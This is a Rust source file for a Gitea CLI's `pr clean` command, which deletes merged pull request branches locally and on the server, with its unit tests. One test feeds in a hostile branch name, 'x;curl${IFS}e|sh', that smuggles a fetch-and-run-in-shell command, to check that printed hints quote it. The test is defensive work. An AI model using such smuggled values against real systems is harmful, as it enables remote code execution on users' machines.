//! `gea pr clean` — delete a merged or closed pull request's branches: the local one, the head
//! branch on the server, and a fork's remote nothing tracks any more.
//!
//! Everything goes through [`super::cleanup`], the same path `pr merge -d` and `pr close -d` take.
//! The difference is that here tidying is the whole job, so a branch that cannot be deleted safely
//! is an error (exit 1), and in that case nothing on the server is deleted either: the local
//! branch is decided first.
//!
//! The local branch is found by the pull request's head commit, so one checked out under another
//! name (`gea pr checkout 42 -b review`) is found too; `--ignore-sha` looks for it by name only.

use clap::Args as ClapArgs;
use gitea_client::Api;
use gitea_core::config::HostKey;
use gitea_core::context::git::GitCtx;
use gitea_core::context::remote_url::RemoteTarget;
use gitea_core::types::RepoSlug;
use gitea_core::{Error, ErrorKind, Result};

use super::cleanup::{self, FastForward, Inspected, KeptBecause, Match, Pruned, RemoteHead};
use super::common;
use crate::args::{PrSelector, PrState};
use crate::cmd::support::{self, usage};
use crate::global::GlobalOpts;
use crate::output::Term;
use crate::output::table::defang_line;
use crate::runtime::Runtime;

#[derive(Debug, ClapArgs)]
#[command(long_about = "\
Delete a merged or closed pull request's branches.

Deletes the local branch (found by the pull request's head commit, so a renamed one
too), switching to the base branch and fast-forwarding it first if you are on it;
then the head branch on the server, unless it is in a fork or a protection rule covers
it; then a fork's remote no other branch tracks. Nothing is deleted, and the command
exits 1, when the local branch has commits the pull request does not have, when the
server branch has moved, or when other open pull requests use it as base or head
(deleting it would close them) or come from the same fork branch.

  gea pr clean
  gea pr clean 42
  gea pr clean 42 --ignore-sha")]
pub struct Args {
    /// Pull request number, URL, or branch. Defaults to the branch you are on
    #[arg(value_name = "PR")]
    pub pr: Option<PrSelector>,

    /// Find the local branch by name instead of by the pull request's head commit
    #[arg(long)]
    pub ignore_sha: bool,
}

pub async fn run(rt: &Runtime, globals: &GlobalOpts, args: &Args) -> Result<()> {
    gitea_core::context::require_git_repo(rt.git())?;
    let api = support::api(rt);
    let found = common::find(rt, globals, &api, args.pr.as_ref()).await?;
    let remote = crate::cmd::repo::remote_for(rt, &found.slug).ok().flatten();
    let by = if args.ignore_sha { Match::Name } else { Match::HeadSha };
    let here = Here {
        git: rt.git(),
        api: &api,
        term: rt.term(),
        target: rt.remote_target(),
        debug: rt.is_debug(),
    };
    tidy(&here, &found, remote.as_deref(), by).await
}

/// Where `pr clean` works: the checkout, the server, the terminal and the instance.
struct Here<'a> {
    git: &'a dyn GitCtx,
    api: &'a Api,
    term: &'a Term,
    /// The instance, and the remote URLs that are on it.
    target: RemoteTarget<'a>,
    /// `--debug`: say what was not looked into even for a repository that is no fork.
    debug: bool,
}

/// The local branch, then the head branch on the server, then a fork's remote.
///
/// The server branch is inspected before anything is deleted: when it has to stay for a reason
/// that may pass (it moved, or another open pull request uses it, whose local branch this may
/// well be), nothing is. A fork's head is not ours to delete, but another open pull request
/// from the same fork branch still keeps the local branch. The delete itself inspects again,
/// since the local steps fetch, and the branch can move meanwhile.
async fn tidy(
    here: &Here<'_>,
    found: &common::Found,
    remote: Option<&str>,
    by: Match,
) -> Result<()> {
    let Here { git, api, term, target, debug } = *here;
    // The base's fast-forward, done, that left the uncommitted changes in conflict, or that
    // could not be checked for them: the answer, as `(base, checked)`.
    let mut left_in_conflict: Option<(String, bool)> = None;
    let host = target.key;
    let n = found.pr.number;
    if PrState::from(&found.pr).is_open() {
        return Err(usage(format!("#{n} is still open; merge or close it first")));
    }
    // Compared with where the pull request was merged, not where `head.sha` (which follows the
    // branch) says it is now: commits pushed since are not the pull request's.
    let found = &cleanup::as_merged(api, found).await?;
    // The fork network is walked once: the delete below inspects again, from what this found.
    let mut network = cleanup::Network::new(debug);
    match cleanup::inspect_remote_head(api, &found.slug, &found.pr, &mut network).await? {
        // Only a local branch there is to delete can be the other pull request's.
        Inspected::Stays(RemoteHead::NotOurs) if cleanup::find_local(git, found, by).is_some() => {
            let users = cleanup::fork_head_in_use(api, &found.slug, &found.pr).await?;
            if !users.is_empty() {
                return Err(local_in_use(found, &users));
            }
        }
        Inspected::Stays(stays) => {
            if let Some(refused) = refusal(&stays, host) {
                return Err(refused);
            }
        }
        Inspected::Deletable(_) => {}
    }
    // A branch found by commit alone may be another pull request's: kept, with a note.
    let pruned = match cleanup::claimed_elsewhere(api, git, found, by).await? {
        Some(said) => {
            support::note(term, &defang_line(&said));
            None
        }
        None => Some(cleanup::prune(git, found, remote, by)?),
    };
    match &pruned {
        None => {}
        Some(Pruned::Kept { branch, why }) => return Err(kept(branch, why, n.get(), remote)),
        Some(Pruned::NothingLocal) => support::note(
            term,
            &format!(
                "no local branch belongs to #{n}, so only its branch on the server is cleaned up"
            ),
        ),
        Some(Pruned::Deleted { branch, switched_to }) => {
            if let Some(base) = switched_to {
                let mut conflicts = None;
                let level = remote
                    .map_or(Ok(FastForward::Failed), |r| cleanup::fast_forward(git, base, r))?;
                let said = match level {
                    FastForward::Done => format!("switched to {base} and fast-forwarded it"),
                    FastForward::Failed => format!(
                        "switched to {base}; it could not be fast-forwarded, so `git pull` it"
                    ),
                    FastForward::InTheWay(blocked) => format!(
                        "switched to {base}; fast-forwarding it would {}, so move {} aside and \
                         `git pull` it",
                        blocked.said(),
                        blocked.them()
                    ),
                    // Warned at once, so no later failure can drop it, and the command's answer
                    // once the rest is cleaned up.
                    FastForward::Conflicts(said) => {
                        support::warn(&conflicts_warning(base, &said));
                        conflicts = Some((base.clone(), true));
                        format!("switched to {base}, but its fast-forward left conflicts")
                    }
                    FastForward::Unchecked(why) => {
                        support::warn(&defang_line(&format!(
                            "warning: switched to {base} and fast-forwarded it, but git could \
                             not say whether that left the uncommitted changes in conflict \
                             ({why}); look with `git status`"
                        )));
                        conflicts = Some((base.clone(), false));
                        format!("switched to {base} and fast-forwarded it, unchecked for conflicts")
                    }
                };
                support::note(term, &defang_line(&said));
                left_in_conflict = conflicts;
            }
            support::note(term, &defang_line(&format!("deleted local branch {branch}")));
        }
    }

    // The record `pr checkout --detach` kept of its head goes with its local branch.
    // (Not while a worktree's HEAD is on it.)
    super::checkout::forget_detached(git, n.get());

    let done = cleanup::delete_remote_head(api, &found.slug, &found.pr, &mut network).await?;
    if let Some(refused) = refusal(&done, host) {
        // It changed since the first look, while the local steps above ran; those stand.
        if matches!(pruned, Some(Pruned::Deleted { .. })) {
            support::note(term, "the server branch changed while the local branch was cleaned up");
        }
        return Err(refused);
    }
    cleanup::note_remote_head(term, host, &done);

    if let Some(fork) = fork_slug(found)
        && let Ok(Some(fork_remote)) =
            crate::cmd::repo::remote_in(git, target, &fork, crate::cmd::repo::RemoteUse::Fetch)
        && let Some(outcome) = cleanup::drop_unused_fork_remote(git, &fork_remote, remote)
    {
        let said = match outcome {
            cleanup::ForkRemote::Removed(gone) => {
                format!("removed the remote {gone}, which no branch uses")
            }
            cleanup::ForkRemote::NotOurs(kept) => format!(
                "kept the remote {kept}: no branch uses it, but gea did not add it; `{}` if you \
                 no longer need it",
                support::git_hint(&["remote", "remove", &kept])
            ),
        };
        support::note(term, &defang_line(&said));
    }
    // What `-f` set aside over time stays until dropped: said here, where things are tidied.
    if let Some(said) = support::kept_refs_note(git) {
        support::note(term, &defang_line(&said));
    }
    // Done, but in conflict (exit 1); what and how to recover is in the warning already said.
    match left_in_conflict {
        Some((base, true)) => Err(Error::new(ErrorKind::WorkTreeConflict {
            resource: Some(defang_line(&format!("branch {base}"))),
            state: Some("in conflict".to_owned()),
            found: defang_line(&format!(
                "#{n} is cleaned up, but fast-forwarding {base} left the uncommitted changes in \
                 conflict: see the warning above"
            )),
        })),
        // Moved, unchecked (exit 1): not said to be fine when it may not be.
        Some((base, false)) => Err(Error::new(ErrorKind::WorkTreeConflict {
            resource: Some(defang_line(&format!("branch {base}"))),
            state: Some("unchecked for conflicts".to_owned()),
            found: defang_line(&format!(
                "#{n} is cleaned up and {base} fast-forwarded, but git could not say whether \
                 the uncommitted changes are in conflict: look with `git status`"
            )),
        })),
        None => Ok(()),
    }
}

/// The warning for the base's fast-forward that left the uncommitted changes in conflict, said as
/// soon as it is found: `said` names the files, where the changes are kept, and how to have them
/// back.
fn conflicts_warning(base: &str, said: &str) -> String {
    defang_line(&format!("warning: switched to {base}, but {said}"))
}

/// The error for a head branch on the server that has to stay, which `pr clean` exits with;
/// `None` for the reasons that are only a note (a fork's head, an AGit one, the base branch, a
/// protected one: none of them will change, so the local branch is still cleaned up).
fn refusal(stays: &RemoteHead, host: &HostKey) -> Option<Error> {
    let (branch, state, message) = match stays {
        RemoteHead::Moved { branch, now, commits } => {
            (branch, "moved past the pull request", cleanup::moved(branch, now, commits))
        }
        RemoteHead::InUse { branch, slug, by, rule } => {
            (branch, "in use by open pull requests", cleanup::in_use(branch, host, slug, by, *rule))
        }
        RemoteHead::Deleted(_)
        | RemoteHead::AlreadyGone(_)
        | RemoteHead::NotOurs
        | RemoteHead::Agit
        | RemoteHead::Protected(_)
        | RemoteHead::RuleProtected { .. } => return None,
    };
    Some(Error::new(ErrorKind::StateConflict {
        resource: Some(format!("branch {branch}")),
        state: Some(state.to_owned()),
        server_message: message,
    }))
}

/// The refusal for a fork's head that other open pull requests here still come from.
fn local_in_use(found: &common::Found, by: &[cleanup::UsedBy]) -> Error {
    let head = found.pr.head.as_ref().map(|h| h.r#ref.as_str()).unwrap_or_default();
    let list: Vec<String> = by.iter().map(|u| format!("#{}", u.number)).collect();
    Error::new(ErrorKind::StateConflict {
        resource: Some(format!("branch {}", defang_line(head))),
        state: Some("in use by open pull requests".to_owned()),
        server_message: defang_line(&format!(
            "kept everything: open pull request{} {} come{} from the same fork branch {head}, \
             so its local branch and remote are still in use; merge or close {} first",
            if by.len() == 1 { "" } else { "s" },
            list.join(", "),
            if by.len() == 1 { "s" } else { "" },
            if by.len() == 1 { "it" } else { "them" },
        )),
    })
}

/// The fork the head lives in, when it is not the base repository.
fn fork_slug(found: &common::Found) -> Option<RepoSlug> {
    if common::is_agit(&found.pr) || common::head_is_base(&found.slug, &found.pr) {
        return None;
    }
    found.pr.head.as_ref()?.repo.as_ref()?.full_name.parse().ok()
}

/// Why the local branch was kept, as the error `pr clean` exits with.
fn kept(branch: &str, why: &KeptBecause, n: i64, remote: Option<&str>) -> Error {
    let delete = defang_line(&support::git_hint(&["branch", "-D", branch]));
    let branch = defang_line(branch);
    let (state, message) = match why {
        KeptBecause::Unpushed => (
            "has commits the pull request does not",
            format!(
                "local branch {branch} has commits that are not in #{n}, so nothing was deleted; \
                 push them somewhere first, or delete it anyway with `{delete}`"
            ),
        ),
        KeptBecause::HeadUnavailable => (
            "cannot be compared",
            format!(
                "could not fetch #{n}'s head commit to compare {branch} with, so nothing was \
                 deleted; fetch it with `{}` and run again",
                defang_line(&support::git_hint(&[
                    "fetch",
                    remote.unwrap_or("REMOTE"),
                    &format!("refs/pull/{n}/head"),
                ]))
            ),
        ),
        KeptBecause::CheckedOutElsewhere(path) => (
            "checked out elsewhere",
            format!(
                "local branch {branch} is checked out in the worktree at {}, so nothing was \
                 deleted; switch that worktree away and run again",
                defang_line(path)
            ),
        ),
        KeptBecause::NotChecked => (
            "cannot be checked",
            format!(
                "no remote in this checkout points at the repository and #{n}'s head commit is not \
                 here, so local branch {branch} could not be checked against it and nothing was \
                 deleted; add a remote for the repository and run again"
            ),
        ),
        KeptBecause::OnIt => (
            "checked out",
            format!(
                "{branch} is checked out and #{n} names no base branch to switch to, so nothing \
                 was deleted; switch away and run again"
            ),
        ),
        KeptBecause::SwitchRefused(said) => (
            "checked out",
            format!(
                "{branch} is checked out and git refused the switch to the base branch ({}), so \
                 nothing was deleted; switch away and run again",
                defang_line(said)
            ),
        ),
        KeptBecause::InTheWay(blocked) => (
            "checked out",
            format!(
                "{branch} is checked out and switching to the base branch would {}, so nothing \
                 was deleted; move {} aside and run again",
                blocked.said(),
                blocked.them()
            ),
        ),
        KeptBecause::BaseElsewhere { base, path } => (
            "checked out",
            format!(
                "{branch} is checked out, and the base branch {} is checked out in the worktree at \
                 {}, which git will not check out twice, so nothing was deleted; switch away here \
                 (`git switch --detach`) and run again",
                defang_line(base),
                defang_line(path)
            ),
        ),
        KeptBecause::Refused => (
            "not deletable",
            format!("git refused to delete {branch}, so nothing was deleted on the server"),
        ),
    };
    Error::new(ErrorKind::StateConflict {
        resource: Some(format!("branch {branch}")),
        state: Some(state.to_owned()),
        server_message: message,
    })
}

#[cfg(test)]
mod tests {
    use crate::cmd::support::tree_moves::Blocked;
    use std::sync::Arc;

    use gitea_core::context::git::FakeGit;
    use gitea_core::http::FakeTransport;
    use gitea_core::http::transport::Canned;
    use gitea_core::types::ids::IssueIndex;
    use gitea_model::{PrBranchInfo, PullRequest, Repository};

    use super::*;
    use crate::cmd::support::testing;

    const HEAD: &str = "abc0000000000000000000000000000000000000";
    const BRANCH: &str = "/api/v1/repos/o/r/branches/topic";
    const PULLS: &str = "/api/v1/repos/o/r/pulls";
    const REPO: &str = "/api/v1/repos/o/r";
    const FROZEN: &str = "/api/v1/repos/o/r/git/refs/pull/7/head";

    fn found(head_repo: &str, state: &str) -> common::Found {
        let repo = |full: &str| Repository {
            full_name: full.to_owned(),
            clone_url: format!("https://git.example.com/{full}.git"),
            ..Repository::default()
        };
        common::Found {
            slug: RepoSlug::new("o", "r"),
            pr: PullRequest {
                number: IssueIndex::new(7),
                state: state.into(),
                merged: state == "closed",
                head: Some(PrBranchInfo {
                    r#ref: "topic".to_owned(),
                    sha: HEAD.to_owned(),
                    repo: Some(repo(head_repo)),
                    ..PrBranchInfo::default()
                }),
                base: Some(PrBranchInfo { r#ref: "main".to_owned(), ..PrBranchInfo::default() }),
                ..PullRequest::default()
            },
        }
    }

    /// Bug this prevents: a pull request from the repository itself, reached under its old name
    /// (renamed or redirected), taken for a fork, so `pr clean` went looking for the head branch
    /// in a "fork" of the same name. The head and base repositories are compared, by id.
    #[test]
    fn a_renamed_repository_is_not_taken_for_a_fork() {
        let mut at = found("o/renamed", "closed");
        at.slug = RepoSlug::new("o", "r");
        let id = gitea_core::types::ids::RepoId::new(5);
        if let Some(head) = at.pr.head.as_mut() {
            head.repo_id = 5;
            if let Some(repo) = head.repo.as_mut() {
                repo.id = id;
            }
        }
        if let Some(base) = at.pr.base.as_mut() {
            base.repo_id = 5;
            base.repo =
                Some(Repository { full_name: "o/renamed".to_owned(), id, ..Repository::default() });
        }
        assert_eq!(fork_slug(&at), None);
    }

    /// The head branch `topic` on the server at `tip`, and its delete route.
    fn server_at(tip: &str) -> Arc<FakeTransport> {
        stacked_on(tip, "[]")
    }

    /// [`server_at`], with these open pull requests (JSON).
    fn stacked_on(tip: &str, open: &'static str) -> Arc<FakeTransport> {
        let fake =
            testing::on_fn(testing::transport(), "GET", PULLS, move |c| testing::paged(c, open));
        let fake = testing::on(fake, "GET", REPO, Canned::json(200, r#"{"full_name":"o/r"}"#));
        let branch = format!(r#"{{"name":"topic","commit":{{"id":"{tip}"}}}}"#);
        let fake = testing::on(fake, "GET", BRANCH, Canned::json(200, branch));
        let fake = frozen_at(fake, HEAD);
        let fake = testing::on(
            fake,
            "GET",
            &format!("/api/v1/repos/o/r/compare/{HEAD}...{tip}"),
            Canned::json(
                200,
                format!(
                    r#"{{"total_commits":1,"commits":[{{"sha":"{tip}","commit":{{"message":"late fix\n\nbody"}}}}]}}"#
                ),
            ),
        );
        Arc::new(testing::on(fake, "DELETE", BRANCH, testing::empty()))
    }

    /// `refs/pull/7/head` at `sha`: where Gitea left it when the pull request was merged.
    fn frozen_at(fake: FakeTransport, sha: &str) -> FakeTransport {
        let frozen = format!(r#"[{{"ref":"refs/pull/7/head","object":{{"sha":"{sha}"}}}}]"#);
        testing::on(fake, "GET", FROZEN, Canned::json(200, frozen))
    }

    fn server() -> Arc<FakeTransport> {
        server_at(HEAD)
    }

    async fn clean(
        git: &FakeGit,
        fake: &Arc<FakeTransport>,
        found: &common::Found,
        by: Match,
    ) -> Result<()> {
        let api = testing::api_at("https://git.example.com", fake.clone());
        let host = HostKey::parse("git.example.com").unwrap();
        let term = testing::term();
        let target = RemoteTarget { key: &host, ssh_host: None };
        let here = Here { git, api: &api, term: &term, target, debug: false };
        tidy(&here, found, Some("origin"), by).await
    }

    fn deleted(git: &FakeGit, branch: &str) -> bool {
        git.action_starting_with(&["branch", "-D", "--end-of-options", branch]).is_some()
    }

    fn merged_checkout() -> FakeGit {
        FakeGit::repo()
            .with_remote("origin", "https://git.example.com/o/r.git")
            .with_rev(&format!("{HEAD}^{{commit}}"))
    }

    /// Bug this prevents: a feature branch started from the base (`git checkout -b topic
    /// origin/main`, pushed without `-u`) tracks the base, and was taken for the base itself: kept
    /// without a word while the server branch was deleted. A branch named after the head is the
    /// head's, whatever it tracks; only the base and default branch by name are never taken.
    #[tokio::test]
    async fn a_head_branch_tracking_the_base_is_still_the_head() {
        let git = merged_checkout()
            .with_tracking_branch("topic", HEAD, "origin", "main")
            .with_rev("refs/heads/topic")
            .with_ancestor("refs/heads/topic", HEAD);
        let fake = server();
        clean(&git, &fake, &found("o/r", "closed"), Match::Name).await.unwrap();
        assert!(deleted(&git, "topic"), "{:?}", git.command_lines());
        // By commit, a branch tracking the base is still never taken (it may be the base's copy).
        let git = merged_checkout().with_tracking_branch("mine", HEAD, "origin", "main");
        let fake = server();
        clean(&git, &fake, &found("o/r", "closed"), Match::HeadSha).await.unwrap();
        assert!(!deleted(&git, "mine"));
    }

    /// `pr clean` forgets the record `pr checkout --detach` kept of the pull request's head
    /// (`refs/gea/pr/<n>`), with its branches.
    #[tokio::test]
    async fn clean_forgets_a_detached_checkouts_record() {
        let git = merged_checkout().with_ref("refs/gea/pr/7", HEAD);
        let fake = server();
        clean(&git, &fake, &found("o/r", "closed"), Match::HeadSha).await.unwrap();
        let lines = git.command_lines();
        let forgot = format!("update-ref -d refs/gea/pr/7 {HEAD}");
        assert!(lines.contains(&forgot), "{lines:?}");
    }

    /// Bug this prevents: `topic-b`, cut from `topic`'s tip and the head of its own open pull
    /// request, matched #7 by commit and was deleted. A branch found only by commit that is
    /// another open pull request's head, or that tracks another branch, is kept with a note; the
    /// server branch is still cleaned up.
    #[tokio::test]
    async fn a_branch_found_by_commit_that_is_someone_elses_is_kept() {
        let open = r#"[{"number":8,"head":{"ref":"topic-b","sha":"abc0000000000000000000000000000000000000","repo":{"full_name":"o/r"}},"base":{"ref":"main"}}]"#;
        let git = merged_checkout()
            .with_local_branch("topic-b", HEAD, None)
            .with_ancestor("refs/heads/topic-b", HEAD);
        let fake = stacked_on(HEAD, open);
        clean(&git, &fake, &found("o/r", "closed"), Match::HeadSha).await.unwrap();
        assert!(!deleted(&git, "topic-b"), "#8's head stays");
        assert_eq!(testing::calls(&fake, "DELETE", BRANCH).len(), 1, "#7's server branch goes");
        let api = testing::api_at("https://git.example.com", fake.clone());
        let said = cleanup::claimed_elsewhere(&api, &git, &found("o/r", "closed"), Match::HeadSha)
            .await
            .unwrap()
            .expect("kept");
        assert!(said.contains("topic-b") && said.contains("#8"), "{said}");

        // One tracking another branch is somebody's work started from the head, too.
        let git = merged_checkout()
            .with_tracking_branch("wip", HEAD, "origin", "wip")
            .with_ancestor("refs/heads/wip", HEAD);
        let fake = server();
        clean(&git, &fake, &found("o/r", "closed"), Match::HeadSha).await.unwrap();
        assert!(!deleted(&git, "wip"), "it tracks origin/wip, not topic");
        // By name it is the head's whatever it tracks, and by commit with no upstream it is a
        // renamed copy: both are still pruned (the tests above and below).
    }

    /// Bug this prevents: a hostile branch name printed into a `git branch -D` hint as it was,
    /// which runs whatever follows the `;` when copied. Every name in a printed git command is
    /// quoted.
    #[test]
    fn printed_git_commands_quote_hostile_names() {
        let evil = "x;curl${IFS}e|sh";
        let render = |e: &Error| {
            gitea_core::error::render::render(e, gitea_core::error::render::Color::Never)
        };
        let said = render(&kept(evil, &KeptBecause::Unpushed, 7, Some("origin")));
        assert!(said.contains("git branch -D 'x;curl${IFS}e|sh'"), "{said}");
        assert!(!said.contains("-D x;"), "{said}");
    }

    /// Bug this prevents: `git fetch <remote> refs/pull/7/head` in the hint for a head that
    /// could not be fetched, which a shell reads as a redirect from a file named `remote`. The
    /// remote is the one gea fetched from; with none, a bare word stands for it.
    #[test]
    fn an_unavailable_heads_fetch_hint_names_the_remote() {
        let render = |e: &Error| {
            gitea_core::error::render::render(e, gitea_core::error::render::Color::Never)
        };
        let said = render(&kept("topic", &KeptBecause::HeadUnavailable, 7, Some("up")));
        assert!(said.contains("`git fetch up refs/pull/7/head`"), "{said}");
        testing::assert_pasteable(&said);
        let said = render(&kept("topic", &KeptBecause::HeadUnavailable, 7, None));
        assert!(said.contains("`git fetch REMOTE refs/pull/7/head`"), "{said}");
        testing::assert_pasteable(&said);
    }

    /// Bug this prevents: on the merged branch, with the base checked out in another worktree,
    /// the refusal guessed "uncommitted changes?". git will not check out a branch twice; the
    /// refusal now says where the base is checked out.
    #[tokio::test]
    async fn a_base_checked_out_in_another_worktree_is_named() {
        let git = merged_checkout()
            .with_branch("topic")
            .with_worktree_branch("main")
            .with_rev("refs/heads/topic")
            .with_ancestor("refs/heads/topic", HEAD);
        let fake = server();
        let err = clean(&git, &fake, &found("o/r", "closed"), Match::Name).await.unwrap_err();
        let said = gitea_core::error::render::render(&err, gitea_core::error::render::Color::Never);
        assert!(said.contains("/fake/main") && !said.contains("uncommitted"), "{said}");
        assert!(!deleted(&git, "topic"));
        assert!(testing::calls(&fake, "DELETE", BRANCH).is_empty(), "nothing was deleted");
    }

    /// Bug this prevents: git-flow's `develop` → `main`, checked out as `pr/7` (a head named
    /// like the default branch is never the local branch's name) and tracking `develop`, never
    /// found again: by name it is not `develop`, and by commit a branch tracking the default
    /// branch is refused. `pr checkout` records the pull request on the branch it makes, and
    /// that record is matched first.
    #[tokio::test]
    async fn a_branch_checkout_recorded_for_the_pull_request_is_found() {
        let mut flow = found("o/r", "closed");
        if let Some(head) = flow.pr.head.as_mut() {
            head.r#ref = "develop".to_owned();
        }
        if let Some(base) = flow.pr.base.as_mut() {
            base.repo =
                Some(Repository { default_branch: "develop".to_owned(), ..Repository::default() });
        }
        let git = merged_checkout()
            .with_tracking_branch("pr/7", HEAD, "origin", "develop")
            .with_rev("refs/heads/pr/7")
            .with_ancestor("refs/heads/pr/7", HEAD);
        cleanup::record_checkout(&git, "pr/7", &flow.slug, flow.pr.number).unwrap();
        assert_eq!(cleanup::find_local(&git, &flow, Match::HeadSha).as_deref(), Some("pr/7"));
        assert_eq!(cleanup::find_local(&git, &flow, Match::Name).as_deref(), Some("pr/7"));
        clean(&git, &server(), &flow, Match::HeadSha).await.unwrap();
        assert!(deleted(&git, "pr/7"), "{:?}", git.command_lines());
    }

    /// Bug this prevents: after a fast-forward merge, `git switch -c next-thing` from the updated
    /// `main` is at the merged head commit, and `pr clean` deleted it as #7's. A branch found by
    /// commit alone that does not track the head branch is not taken when the base already has
    /// that commit: there it is just where the base is.
    #[tokio::test]
    async fn a_branch_cut_from_the_updated_base_is_not_the_pull_requests() {
        let git = merged_checkout()
            .with_local_branch("main", HEAD, Some("origin"))
            .with_local_branch("next-thing", HEAD, None)
            .with_ancestor("refs/heads/next-thing", HEAD)
            .with_ancestor(HEAD, "refs/heads/main");
        let fake = server();
        clean(&git, &fake, &found("o/r", "closed"), Match::HeadSha).await.unwrap();
        assert!(!deleted(&git, "next-thing"), "{:?}", git.command_lines());
        // Tracking the head branch, it is the head's copy all the same.
        let tracking = merged_checkout()
            .with_tracking_branch("mine", HEAD, "origin", "topic")
            .with_ancestor("refs/heads/mine", HEAD)
            .with_ancestor(HEAD, "refs/heads/main");
        clean(&tracking, &server(), &found("o/r", "closed"), Match::HeadSha).await.unwrap();
        assert!(deleted(&tracking, "mine"), "{:?}", tracking.command_lines());
    }

    /// After an ordinary merge the base is at the merge commit, not the head: a renamed copy of
    /// the head (`git fetch origin pull/7/head:review`) is still #7's by its commit, though the
    /// base has that commit among its ancestors.
    #[tokio::test]
    async fn a_renamed_copy_after_a_merge_commit_is_still_found() {
        let git = merged_checkout()
            .with_local_branch("main", "m000000000000000000000000000000000000000", Some("origin"))
            .with_local_branch("review", HEAD, None)
            .with_ancestor("refs/heads/review", HEAD)
            .with_ancestor(HEAD, "refs/heads/main");
        clean(&git, &server(), &found("o/r", "closed"), Match::HeadSha).await.unwrap();
        assert!(deleted(&git, "review"), "{:?}", git.command_lines());
    }

    #[tokio::test]
    async fn clean_finds_the_branch_by_head_sha_even_when_renamed() {
        let git = merged_checkout()
            .with_local_branch("review-7", HEAD, None)
            .with_ancestor("refs/heads/review-7", HEAD);
        let fake = server();
        clean(&git, &fake, &found("o/r", "closed"), Match::HeadSha).await.unwrap();
        assert!(deleted(&git, "review-7"));
        assert_eq!(testing::calls(&fake, "DELETE", BRANCH).len(), 1, "and the head on the server");
    }

    #[tokio::test]
    async fn ignore_sha_finds_it_by_name() {
        let git = merged_checkout()
            .with_local_branch("review-7", HEAD, None)
            .with_rev("refs/heads/topic")
            .with_ancestor("refs/heads/topic", HEAD);
        clean(&git, &server(), &found("o/r", "closed"), Match::Name).await.unwrap();
        assert!(deleted(&git, "topic"));
        assert!(!deleted(&git, "review-7"), "a branch of another name is not looked at");
    }

    #[tokio::test]
    async fn unpushed_commits_keep_everything_and_exit_one() {
        // `topic` is at a commit the head does not contain.
        let git = merged_checkout().with_rev("refs/heads/topic");
        let fake = server();
        let err = clean(&git, &fake, &found("o/r", "closed"), Match::Name).await.unwrap_err();
        assert_eq!(err.exit_code(), 1);
        let said = gitea_core::error::render::render(&err, gitea_core::error::render::Color::Never);
        assert!(said.contains("git branch -D topic"), "{said}");
        assert!(!deleted(&git, "topic"));
        assert!(testing::calls(&fake, "DELETE", BRANCH).is_empty(), "nothing remote either");
    }

    #[tokio::test]
    async fn on_the_branch_switches_to_base_and_fast_forwards() {
        let git = merged_checkout()
            .with_advertised("refs/heads/main", "basetip")
            .with_rev("basetip^{commit}")
            .with_branch("topic")
            .with_rev("refs/heads/topic")
            .with_ancestor("refs/heads/topic", HEAD);
        clean(&git, &server(), &found("o/r", "closed"), Match::Name).await.unwrap();
        let lines = git.command_lines().join("\n");
        assert!(lines.contains("checkout --no-overwrite-ignore main"), "{lines}");
        // The commit the fetch brought, not `origin/main`, which a single-branch clone (or a
        // narrowed refspec) never updates.
        assert!(
            lines.contains("merge --ff-only --no-overwrite-ignore --end-of-options basetip"),
            "{lines}"
        );
        assert!(deleted(&git, "topic"));
    }

    /// Bug this prevents: a clean whose base fast-forward left autostash conflicts exiting 2,
    /// as a usage error, though it did what it was asked, and repeating the warning's whole text.
    /// It exits 1, done but in conflict, pointing at the warning.
    #[tokio::test]
    async fn a_clean_that_left_conflicts_exits_one() {
        let git = merged_checkout()
            .with_advertised("refs/heads/main", "basetip")
            .with_rev("basetip^{commit}")
            .with_branch("topic")
            .with_rev("refs/heads/topic")
            .with_ancestor("refs/heads/topic", HEAD)
            .with_status("UU f.txt");
        let e = clean(&git, &server(), &found("o/r", "closed"), Match::Name).await.unwrap_err();
        assert_eq!(e.exit_code(), 1, "{e}");
        let shown = gitea_core::error::render::render(&e, gitea_core::error::render::Color::Never);
        assert!(!shown.contains("git stash list"), "said once, in the warning: {shown}");
        assert!(shown.contains("the warning above"), "{shown}");
        assert!(deleted(&git, "topic"), "the clean itself was done");
    }

    /// Bug this prevents: a clean whose base was fast-forwarded but could not be checked for
    /// conflicts saying it "could not be fast-forwarded" and exiting 0. It says the branch moved
    /// unchecked, how to look (`git status`), and exits 1.
    #[tokio::test]
    async fn a_fast_forward_that_could_not_be_checked_exits_one() {
        let git = merged_checkout()
            .with_advertised("refs/heads/main", "basetip")
            .with_rev("basetip^{commit}")
            .with_branch("topic")
            .with_rev("refs/heads/topic")
            .with_ancestor("refs/heads/topic", HEAD)
            .with_failing_status();
        let e = clean(&git, &server(), &found("o/r", "closed"), Match::Name).await.unwrap_err();
        assert_eq!(e.exit_code(), 1, "{e}");
        let shown = gitea_core::error::render::render(&e, gitea_core::error::render::Color::Never);
        assert!(shown.contains("main fast-forwarded") && shown.contains("git status"), "{shown}");
        assert!(!shown.contains("could not be fast-forwarded"), "{shown}");
        assert!(deleted(&git, "topic"), "the clean itself was done");
    }

    /// Bug this prevents: switching to the base replacing an ignored file the base tracks, or
    /// a refusal read as "uncommitted changes?". git refuses (`--no-overwrite-ignore`), and the
    /// branch is kept with the files named; nothing is deleted, here or on the server.
    #[tokio::test]
    async fn files_in_the_way_of_the_base_keep_the_branch_and_are_named() {
        let git = merged_checkout()
            .with_branch("topic")
            .with_rev("refs/heads/topic")
            .with_ancestor("refs/heads/topic", HEAD)
            .with_in_the_way(&["config/local.toml"]);
        let fake = server();
        let e = clean(&git, &fake, &found("o/r", "closed"), Match::Name).await.unwrap_err();
        let said = gitea_core::error::render::render(&e, gitea_core::error::render::Color::Never);
        assert!(said.contains("config/local.toml"), "{said}");
        assert!(!said.contains("uncommitted changes?"), "{said}");
        assert!(!deleted(&git, "topic"));
        assert!(testing::calls(&fake, "DELETE", BRANCH).is_empty());
    }

    /// Bug this prevents: switching to the base refused over untracked files it would remove,
    /// reported in git's words alone. The branch is kept and the files are named.
    #[tokio::test]
    async fn files_the_base_would_remove_keep_the_branch_and_are_named() {
        let git = merged_checkout()
            .with_branch("topic")
            .with_rev("refs/heads/topic")
            .with_ancestor("refs/heads/topic", HEAD)
            .with_removed_in_the_way(&["notes/draft.md"]);
        let fake = server();
        let e = clean(&git, &fake, &found("o/r", "closed"), Match::Name).await.unwrap_err();
        let said = gitea_core::error::render::render(&e, gitea_core::error::render::Color::Never);
        assert!(
            said.contains("remove 1 untracked file you have locally: notes/draft.md"),
            "{said}"
        );
        assert!(!deleted(&git, "topic"));
        assert!(testing::calls(&fake, "DELETE", BRANCH).is_empty());
    }

